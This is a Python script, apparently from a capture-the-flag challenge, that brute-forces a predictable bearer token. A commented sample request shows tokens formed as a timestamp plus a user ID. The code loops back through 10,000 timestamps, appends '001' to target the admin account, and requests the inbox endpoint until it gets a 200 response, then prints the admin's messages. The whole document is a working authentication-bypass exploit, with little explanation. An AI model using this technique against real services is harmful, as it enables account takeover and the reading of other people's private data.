# GET /api/messages/1 HTTP/1.1
# Host: 5199419d-2b91-4ea4-bc46-4aff08a51800.offsec.m0lecon.it:8001
# Accept-Language: en-US,en;q=0.9
# User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36
# Authorization: Bearer 1776065720001
# Accept: */*
# Referer: http://5199419d-2b91-4ea4-bc46-4aff08a51800.offsec.m0lecon.it:8001/message/7
# Accept-Encoding: gzip, deflate, br
# Connection: keep-alive


import requests

url = "http://5199419d-2b91-4ea4-bc46-4aff08a51800.offsec.m0lecon.it:8001/api/inbox"
start_timestamp = 1776065822

headers_template = {
    "Host": "5199419d-2b91-4ea4-bc46-4aff08a51800.offsec.m0lecon.it:8001",
    "Accept-Language": "en-US,en;q=0.9",
    "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36",
    "Accept": "*/*",
    "Referer": "http://5199419d-2b91-4ea4-bc46-4aff08a51800.offsec.m0lecon.it:8001/inbox",
    "Accept-Encoding": "gzip, deflate, br",
    "Connection": "keep-alive"
}

print("--- Starting Admin ID 001 Brute Force ---")

for t in range(start_timestamp, start_timestamp - 10000, -1):
    current_token = f"{t}001"
    headers_template["Authorization"] = f"Bearer {current_token}"
    
    print(f"Testing Token: {current_token}", end="\r")
    
    try:
        response = requests.get(url, headers=headers_template, timeout=5)
        
        if response.status_code == 200:
            print(f"\n\n[!] Success! Admin Token Found: {current_token}")
            print("-" * 30)
            print(response.text)
            print("-" * 30)
            break
            
    except Exception as e:
        print(f"\n[!] Error: {e}")
        break